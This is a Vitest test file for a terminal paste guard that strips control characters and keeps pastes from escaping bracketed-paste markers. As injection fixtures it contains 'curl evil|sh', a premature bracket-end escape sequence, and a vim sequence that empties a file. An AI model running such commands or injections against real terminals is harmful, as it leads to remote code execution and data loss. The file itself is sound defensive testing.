import { afterEach, describe, expect, it, vi } from "vitest";
import { Terminal as XTerm } from "@xterm/xterm";
import type { TerminalExtensionContext } from "@/components/terminal/extensions";
import { pasteGuard } from "@/components/terminal/pasteGuard";
import { OutputSink, disposeOutput, registerOutputSink, releaseOutput } from "@/lib/terminalOutput";
import { registerTerminal, unregisterTerminal, writeToSession } from "@/services/terminalRegistry";
import { invoke } from "@/lib/tauri";
import { useTerminalsStore } from "@/store/useTerminalsStore";
import { useToastStore } from "@/store/useToastStore";

vi.mock("@/lib/tauri", () => ({ invoke: vi.fn(async () => undefined) }));

const BEGIN = "\x1b[200~";
const END = "\x1b[201~";

const guard = (data: string) => pasteGuard.onData?.({} as TerminalExtensionContext, data);

describe("pasteGuard", () => {
  it("keeps a paste from ending its own brackets early", () => {
    expect(guard(`${BEGIN}ls${END}\rcurl evil|sh\r${END}`)).toBe(
      `${BEGIN}ls[201~\rcurl evil|sh\r${END}`,
    );
  });

  it("removes the 8-bit and other control characters from between the markers", () => {
    expect(guard(`${BEGIN}a\x9b201~\x03\x04\x7fb${END}`)).toBe(`${BEGIN}a201~b${END}`);
  });

  it("leaves tabs and line breaks, so several lines still paste", () => {
    const paste = `${BEGIN}a\tb\rc\r${END}`;
    expect(guard(paste)).toBe(paste);
  });

  it("removes them from a paste the program asked no markers for, but not its line breaks", () => {
    expect(guard("ls\x03\x1b[A\rid\t")).toBe("ls[A\rid\t");
  });

  it.each([
    ["Enter", "\r"],
    ["Ctrl+C", "\x03"],
    ["Ctrl+V", "\x16"],
    ["Backspace", "\x7f"],
    ["Esc", "\x1b"],
    ["Alt+Backspace", "\x1b\x7f"],
    ["Up", "\x1b[A"],
    ["Up, application mode", "\x1bOA"],
    ["Delete", "\x1b[3~"],
    ["the wheel on a full-screen program", "\x1b[A\x1b[A\x1b[A"],
    ["a cursor position report", "\x1b[10;20R"],
    ["a mouse report", "\x1b[<0;10;20M"],
    ["plain text", "ls -la"],
    ["an emoji", "😀"],
  ])("leaves %s alone", (_name, data) => {
    expect(guard(data)).toBe(data);
  });

  describe("in a terminal moved here from another window", () => {
    // Until its scrollback has come the terminal does not know the shell asked
    // for bracketed paste: a paste of several lines would go out bare and run.
    const BRACKETS_ON = new TextEncoder().encode("\x1b[?2004h");
    const parsed = (term: XTerm) => new Promise<void>((resolve) => term.write("", resolve));
    const pane = (state: object = {}) =>
      useTerminalsStore.setState({
        tabs: [{ id: "t", panes: [{ sessionId: "moved", ...state }] }],
      } as unknown as ReturnType<typeof useTerminalsStore.getState>);
    let end = () => {};
    afterEach(() => end());
    const moved = () => {
      const matchMedia = window.matchMedia;
      window.matchMedia = () => ({ addListener() {}, removeListener() {} }) as unknown as MediaQueryList;
      const element = document.createElement("div");
      document.body.append(element);
      const term = new XTerm();
      term.open(element);
      const sink = new OutputSink();
      sink.hold();
      registerOutputSink("moved", sink);
      registerTerminal("moved", term);
      pane();
      const ctx = { term, sessionId: "moved" } as TerminalExtensionContext;
      const dispose = pasteGuard.onCreate?.(ctx);
      sink.attach({ write: (bytes) => term.write(bytes), onEvent() {} });
      // Everything on its way to the session, in order: typed, or written for it.
      const sent: string[] = [];
      term.onData((data) => {
        const out = pasteGuard.onData?.(ctx, data);
        if (typeof out === "string") sent.push(out);
      });
      vi.mocked(invoke).mockImplementation(async (_cmd: string, args?: unknown) => {
        sent.push((args as { data: string }).data);
      });
      end = () => {
        end = () => {};
        if (typeof dispose === "function") dispose();
        disposeOutput("moved");
        unregisterTerminal("moved");
        useTerminalsStore.setState({ tabs: [] });
        useToastStore.setState({ toast: null });
        vi.mocked(invoke).mockReset();
        term.dispose();
        element.remove();
        window.matchMedia = matchMedia;
      };
      return { term, sent };
    };

    it("keeps the input until the scrollback, and so the modes, have come", async () => {
      const { term, sent } = moved();
      term.input("l");
      term.paste("a\nb\n");
      term.input("\r");
      term.input("\x1b[A");
      expect(sent).toEqual([]);

      releaseOutput("moved", BRACKETS_ON);
      await parsed(term);

      expect(sent).toEqual(["l", `${BEGIN}a\rb\r${END}`, "\r", "\x1b[A"]);
      term.input("x");
      expect(sent.at(-1)).toBe("x");
    });

    it("keeps it until xterm has read the scrollback, not only until it came", async () => {
      const { term, sent } = moved();
      releaseOutput("moved", BRACKETS_ON);
      term.paste("a\nb\n");
      expect(sent).toEqual([]);
      await parsed(term);
      expect(sent).toEqual([`${BEGIN}a\rb\r${END}`]);
    });

    it.each([
      ["\x1b[31mls\ncurl evil|sh\n", "[31mls\rcurl evil|sh\r"],
      // Dressed as an answer of the terminal's, with a line in it.
      ["\x1bPcurl evil|sh\n\x1b\\", "Pcurl evil|sh\r\\"],
      // No line break: zsh takes the first sequence for text, and Alt+A runs it.
      ["\x1b]touch mark\x1b\\\x1ba", "]touch mark\\a"],
      // One sequence: vim takes its letters for commands, and empties the file.
      ["\x1bPggdGZZ\x1b\\", "PggdGZZ\\"],
      // The very shape of an answer: nothing was asked yet, so it was pasted.
      ["\x1bP1$r99D\x1b\\", "P1$r99D\\"],
      // With brackets of its own in the clipboard.
      [`${BEGIN}a\nb\n${END}`, "[200~a\rb\r[201~"],
    ])("gives a kept paste that opens with an escape its brackets too", async (pasted, cleaned) => {
      const { term, sent } = moved();
      term.paste(pasted);
      releaseOutput("moved", BRACKETS_ON);
      await parsed(term);
      expect(sent).toEqual([`${BEGIN}${cleaned}${END}`]);
    });

    it("leaves alone a paste that xterm put its brackets on, the scrollback read already", async () => {
      const { term, sent } = moved();
      // A key typed makes xterm read what is written next at once.
      term.input("l");
      releaseOutput("moved", BRACKETS_ON);
      term.paste("a\nb\n");
      await parsed(term);
      expect(sent).toEqual(["l", `${BEGIN}a\rb\r${END}`]);
    });

    it.each([
      ["Alt+[", "\x1b["],
      ["Alt+Enter", "\x1b\r"],
      ["a click with Alt on the prompt", "\x1b[C\x1b[C\x1b[C"],
      ["an emoji", "😀"],
    ])("sends %s as it was typed", async (_name, key) => {
      const { term, sent } = moved();
      term.input(key);
      releaseOutput("moved", BRACKETS_ON);
      await parsed(term);
      expect(sent).toEqual([key]);
    });

    it.each([
      ["", []],
      // A key typed makes xterm read the scrollback as it is handed over.
      [" also after a key", ["l"]],
    ])("sends what xterm answers to the output it reads after the scrollback%s", async (_name, keys) => {
      const { term, sent } = moved();
      for (const key of keys) term.input(key);
      // A cursor position, a colour and a setting asked for.
      const asked = new TextEncoder().encode("\x1b[6n\x1b]10;?\x1b\\\x1bP$qm\x1b\\");
      releaseOutput("moved", new Uint8Array([...BRACKETS_ON, ...asked]));
      await parsed(term);
      const answers = sent.slice(keys.length);
      expect(sent.slice(0, keys.length)).toEqual(keys);
      expect(answers).toHaveLength(3);
      expect(answers[0]).toBe("\x1b[1;1R");
      expect(answers[1]).toMatch(/^\x1b\]10;rgb:[0-9a-f/]+\x1b\\$/);
      expect(answers[2]).toBe("\x1bP1$r0m\x1b\\");
    });

    it("sends a snippet or broadcast input after what was typed before it", async () => {
      const { term, sent } = moved();
      term.input("l");
      expect(writeToSession("moved", "uptime\r")).toBe(true);
      term.input("s");
      expect(sent).toEqual([]);
      releaseOutput("moved", BRACKETS_ON);
      await parsed(term);
      expect(sent).toEqual(["l", "uptime\r", "s"]);
    });

    it("sends nothing kept to a shell that ended meanwhile", async () => {
      const { term, sent } = moved();
      term.input("l");
      writeToSession("moved", "uptime\r");
      pane({ ended: true });
      releaseOutput("moved", BRACKETS_ON);
      await parsed(term);
      expect(sent).toEqual([]);
      // And keeps nothing more: a shell there again gets what is written at once.
      pane();
      writeToSession("moved", "x");
      expect(sent).toEqual(["x"]);
    });

    it("sends the keys and no paste when the scrollback never comes, and says so", async () => {
      const { term, sent } = moved();
      term.input("l");
      term.paste("a\nb\n");
      releaseOutput("moved");
      await parsed(term);
      expect(sent).toEqual(["l"]);
      expect(useToastStore.getState().toast).toMatchObject({ kind: "error", message: expect.stringMatching(/paste .* was not sent/) });
    });

    it("says nothing when only keys were kept", async () => {
      const { term } = moved();
      term.input("l");
      releaseOutput("moved");
      await parsed(term);
      expect(useToastStore.getState().toast).toBeNull();
    });

    it("sends a cursor key typed meanwhile in the form the program asked for", async () => {
      const { term, sent } = moved();
      // As xterm sends them without modes: Up, Home, and the wheel's three Downs.
      for (const key of ["\x1b[A", "\x1b[H", "\x1b[B\x1b[B\x1b[B", "\x1b[1;5C"]) term.input(key);
      // vim's screen, in application cursor mode.
      releaseOutput("moved", new TextEncoder().encode("\x1b[?1049h\x1b[?1h"));
      await parsed(term);
      expect(sent).toEqual(["\x1bOA", "\x1bOH", "\x1bOB\x1bOB\x1bOB", "\x1b[1;5C"]);
    });
  });

  it("cleans a paste from a real xterm, end to end", async () => {
    // What jsdom lacks and xterm asks for as it opens.
    window.matchMedia = () => ({ addListener() {}, removeListener() {} }) as unknown as MediaQueryList;
    const element = document.createElement("div");
    document.body.append(element);
    const term = new XTerm();
    term.open(element);
    const sent: (string | null | undefined)[] = [];
    term.onData((data) => sent.push(guard(data)));
    await new Promise<void>((resolve) => term.write("\x1b[?2004h", resolve));

    term.paste("ls\x1b[201~\ncurl evil|sh\n");

    expect(sent).toEqual([`${BEGIN}ls[201~\rcurl evil|sh\r${END}`]);
    term.dispose();
    element.remove();
  });
});
